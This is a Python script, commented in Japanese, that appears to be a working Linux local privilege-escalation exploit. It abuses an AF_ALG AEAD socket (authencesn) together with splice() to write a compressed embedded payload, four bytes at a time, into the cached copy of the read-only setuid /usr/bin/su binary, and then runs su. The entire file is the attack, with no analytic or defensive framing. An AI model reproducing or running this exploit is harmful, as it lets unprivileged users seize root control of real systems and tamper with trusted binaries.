#!/usr/bin/env python3

import os
import zlib
import socket

pid = os.getpid()

print(f"PID = {pid}")

# 16進数文字列をバイト列に変換する
def hex_to_bytes(hex_string):
    return bytes.fromhex(hex_string)

i = 0

def process_chunk(file_fd, offset, chunk):
    global i
    print("i=" ,i, "file_fd=", file_fd, "offset=", offset, "chunk=", chunk)
    i= i+ 1
    # AF_ALG の AEAD ソケットを作成
    crypto_socket = socket.socket(
        socket.AF_ALG,       # 38
        socket.SOCK_SEQPACKET,  # 5
        0
    )

    # 使用する暗号アルゴリズムを指定
    crypto_socket.bind(
        (
            "aead",
            "authencesn(hmac(sha256),cbc(aes))"
        )
    )

    
    
    # setsockopt() のオプションレベル
    option_level = 279

    set_socket_option = crypto_socket.setsockopt

    # 暗号鍵などを設定
    set_socket_option(
        option_level,
        1,
        hex_to_bytes(
            "0800010000000010" +
            "0" * 64
        )
    )

    # AEAD関連の設定
    set_socket_option(
        option_level,
        5,
        None,
        4
    )

    # AEAD用の操作ソケットを取得
    operation_socket, _ = crypto_socket.accept()

    # ファイルから読み出す位置
    file_offset = offset + 4

    # 1バイトの値
    zero_byte = hex_to_bytes("00")

    # AEADソケットへデータと暗号化関連の
    # ancillary dataを送信
    operation_socket.sendmsg(
        [
            b"A" * 4 + chunk
        ],
        [
            (
                option_level,
                3,
                zero_byte * 4
            ),
            (
                option_level,
                2,
                b"\x10" + zero_byte * 19
            ),
            (
                option_level,
                4,
                b"\x08" + zero_byte * 3
            ),
        ],
        32768
    )

    # print(operation_socket)
    print("=== sendmsg ===")

    payload = b"A" * 4 + chunk

    print("payload:")
    print("  raw  =", payload)
    print("  hex  =", payload.hex())
    print("  size =", len(payload))

    # pipeを作成
    pipe_read_fd, pipe_write_fd = os.pipe()

    # splice() を使用する
    splice = os.splice

    # ファイル → pipe
    splice(
        file_fd,
        pipe_write_fd,
        file_offset,
        offset_src=0
    )

    # pipe → AF_ALGソケット
    splice(
        pipe_read_fd,
        operation_socket.fileno(),
        file_offset
    )

    # ソケットから8 + offsetバイト読み出す
    try:
        operation_socket.recv(8 + offset)
    except:
        pass


# /usr/bin/su を読み取り専用で開く
su_file_fd = os.open(
    "/usr/bin/su",
    os.O_RDONLY
)


# 圧縮されたデータを展開する
compressed_data = hex_to_bytes(
    "78daab77f57163626464800126063b0610af82c101cc7760c0040e0c160c301d209a154d16999e07e5c1680601086578c0f0ff864c7e568f5e5b7e10f75b9675c44c7e56c3ff593611fcacfa499979fac5190c0c0c0032c310d3"
)

decompressed_data = zlib.decompress(
    compressed_data
)

data = (
b'\x01\x01\x01\x01\x02\x02\x02\x02\x03\x03\x03\x03\x04\x04\x04\x04\x05\x05\x05\x05\x06\x06\x06\x06\x07\x07\x07\x07\x08\x08\x08\x08\x09\x09\x09\x09'
    b'\x01\x01\x01\x01\x02\x02\x02\x02\x03\x03\x03\x03\x04\x04\x04\x04\x05\x05\x05\x05\x06\x06\x06\x06\x07\x07\x07\x07\x08\x08\x08\x08\x09\x09\x09\x09'
    b'\x01\x01\x01\x01\x02\x02\x02\x02\x03\x03\x03\x03\x04\x04\x04\x04\x05\x05\x05\x05\x06\x06\x06\x06\x07\x07\x07\x07\x08\x08\x08\x08\x09\x09\x09\x09'
    b'\x01\x01\x01\x01\x02\x02\x02\x02\x03\x03\x03\x03\x04\x04\x04\x04\x05\x05\x05\x05\x06\x06\x06\x06\x07\x07\x07\x07\x08\x08\x08\x08\x09\x09\x09\x09'
    b'\x01\x01\x01\x01\x02\x02\x02\x02\x03\x03\x03\x03\x04\x04\x04\x04\x05\x05\x05\x05'
)

# 展開したデータを4バイトずつ処理する
offset = 0

while offset < len(decompressed_data):

    chunk = decompressed_data[
        offset:offset + 4
    ]

    process_chunk(
        su_file_fd,
        offset,
        chunk
    )

    offset += 4



print(decompressed_data)

# 最後に su を実行する
os.system("su")
